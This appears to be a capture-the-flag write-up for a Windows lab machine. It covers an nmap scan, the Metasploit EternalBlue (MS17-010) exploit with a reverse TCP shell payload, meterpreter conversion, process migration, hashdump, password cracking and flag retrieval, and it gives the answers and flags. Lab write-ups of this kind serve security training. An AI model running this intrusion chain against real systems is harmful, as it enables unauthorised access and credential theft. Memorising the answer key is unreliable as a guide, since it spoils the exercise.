# Recon
## Scan the machine. (If you are unsure how to tackle this, I recommend checking out the Nmap room)
**No answer needed**

## How many ports are open with a port number under 1000?
Run `nmap -A -Pn -p- IP`.

**3**

## What is this machine vulnerable to? (Answer in the form of: ms??-???, ex: ms08-067)
In the results of the nmap-scan you can find a service pack. Googling the service pack you find the "Eternalblue SMB Remote Code Execution" that is based on the service pack.

**MS17-010**

# Gain Access
## Start Metasploit
**No answer needed**

## Find the exploitation code we will run against the machine. What is the full path of the code? (Ex: exploit/........)
In Metasploit search "eternalblue" and you find the answer:

**exploit/windows/smb/ms17_010_eternalblue**

## Show options and set the one required value. What is the name of this value? (All caps for submission)
**RHOSTS**

## Usually it would be fine to run this exploit as is; however, for the sake of learning, you should do one more thing before exploiting the target. Enter the following command and press enter:<br/>`set payload windows/x64/shell/reverse_tcp`<br/>With that done, run the exploit!
**No answer needed**

## Confirm that the exploit has run correctly. You may have to press enter for the DOS shell to appear. Background this shell (CTRL + Z). If this failed, you may have to reboot the target VM. Try running it again before a reboot of the target. 
**No answer needed**

# Escalate 
## If you haven't already, background the previously gained shell (CTRL + Z). Research online how to convert a shell to meterpreter shell in metasploit. What is the name of the post module we will use? (Exact path, similar to the exploit we previously selected) 
Search "shell_to_meterpreter".

**post/multi/manage/shell_to_meterpreter**

## Select this (use MODULE_PATH). Show options, what option are we required to change?
**SESSION**

## Set the required option, you may need to list all of the sessions to find your target here. 
**No answer needed**

## Run! If this doesn't work, try completing the exploit from the previous task once more.
**No answer needed**

## Once the meterpreter shell conversion completes, select that session for use.
**No answer needed**

## Verify that we have escalated to NT AUTHORITY\SYSTEM. Run getsystem to confirm this. Feel free to open a dos shell via the command 'shell' and run 'whoami'. This should return that we are indeed system. Background this shell afterwards and select our meterpreter session for usage again. 
**No answer needed**

## List all of the processes running via the 'ps' command. Just because we are system doesn't mean our process is. Find a process towards the bottom of this list that is running at NT AUTHORITY\SYSTEM and write down the process id (far left column).
**No answer needed**

## Migrate to this process using the 'migrate PROCESS_ID' command where the process id is the one you just wrote down in the previous step. This may take several attempts, migrating processes is not very stable. If this fails, you may need to re-run the conversion process or reboot the machine and start once again. If this happens, try a different process next time. 
**No answer needed**

# Cracking
## Within our elevated meterpreter shell, run the command 'hashdump'. This will dump all of the passwords on the machine as long as we have the correct privileges to do so. What is the name of the non-default user? 
Follow the instructions.

**Jon**

## Copy this password hash to a file and research how to crack it. What is the cracked password?
Select a tool of your choice and use it to crack the hash. I used [crackstation](https://crackstation.net/).

**alqfna22**

# Find flags!
## Flag1? This flag can be found at the system root.  
You can find all flags by using `search -f flag*`. You can use `cat "\path\to\file"` to get the contents of the individual flags.

**flag{access_the_machine}**

## Flag2? This flag can be found at the location where passwords are stored within Windows.
**flag{sam_database_elevated_access}**

## flag3? This flag can be found in an excellent location to loot. After all, Administrators usually have pretty interesting things saved. 
**flag{admin_documents_can_be_valuable}**









